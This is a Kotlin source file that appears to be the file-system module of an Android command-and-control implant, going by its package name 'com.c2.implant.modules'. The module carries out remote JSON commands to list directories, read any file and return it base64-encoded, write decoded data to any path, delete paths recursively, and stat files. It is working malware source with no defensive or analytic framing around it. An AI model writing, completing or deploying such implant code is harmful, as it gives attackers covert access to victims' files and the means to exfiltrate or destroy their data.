package com.c2.implant.modules

import android.content.Context
import kotlinx.serialization.json.*
import java.io.File

class FileModule : Module {
    override val name = "file"

    override suspend fun execute(ctx: Context,
                                 args: JsonObject): JsonObject {
        return when (args["op"]?.jsonPrimitive?.content) {
            "list" -> list(args)
            "read" -> read(args)
            "write" -> write(args)
            "delete" -> delete(args)
            "stat" -> stat(args)
            else -> err("unknown_op")
        }
    }

    private fun list(args: JsonObject): JsonObject {
        val path = args["path"]?.jsonPrimitive?.content ?: "/"
        val f = File(path)
        if (!f.exists()) return err("not_found")
        val entries = f.listFiles()?.map {
            buildJsonObject {
                put("name", it.name)
                put("path", it.absolutePath)
                put("is_dir", it.isDirectory)
                put("size", it.length())
                put("mtime", it.lastModified())
            }
        } ?: emptyList()
        return buildJsonObject {
            put("status", "ok")
            put("entries", JsonArray(entries))
        }
    }

    private fun read(args: JsonObject): JsonObject {
        val path = args["path"]?.jsonPrimitive?.content
            ?: return err("no_path")
        val maxBytes = args["max_bytes"]?.jsonPrimitive?.intOrNull ?: 262144
        val f = File(path)
        if (!f.exists() || f.length() > maxBytes * 4)
            return err("too_large_or_missing")
        val bytes = f.readBytes()
        val chunk = bytes.copyOfRange(0, minOf(bytes.size, maxBytes))
        return buildJsonObject {
            put("status", "ok")
            put("size", bytes.size)
            put("truncated", bytes.size > maxBytes)
            put("data", android.util.Base64.encodeToString(chunk,
                android.util.Base64.NO_WRAP))
        }
    }

    private fun write(args: JsonObject): JsonObject {
        val path = args["path"]?.jsonPrimitive?.content
            ?: return err("no_path")
        val data = args["data"]?.jsonPrimitive?.content
            ?: return err("no_data")
        val f = File(path)
        f.parentFile?.mkdirs()
        f.writeBytes(android.util.Base64.decode(data,
            android.util.Base64.NO_WRAP))
        return buildJsonObject { put("status", "ok"); put("path", path) }
    }

    private fun delete(args: JsonObject): JsonObject {
        val path = args["path"]?.jsonPrimitive?.content
            ?: return err("no_path")
        val ok = File(path).deleteRecursively()
        return buildJsonObject {
            put("status", if (ok) "ok" else "failed")
        }
    }

    private fun stat(args: JsonObject): JsonObject {
        val path = args["path"]?.jsonPrimitive?.content
            ?: return err("no_path")
        val f = File(path)
        return buildJsonObject {
            put("status", "ok")
            put("exists", f.exists())
            put("size", f.length())
            put("is_dir", f.isDirectory)
            put("mtime", f.lastModified())
            put("can_read", f.canRead())
            put("can_write", f.canWrite())
        }
    }

    private fun err(m: String) = buildJsonObject {
        put("status", "error"); put("error", m)
    }
}
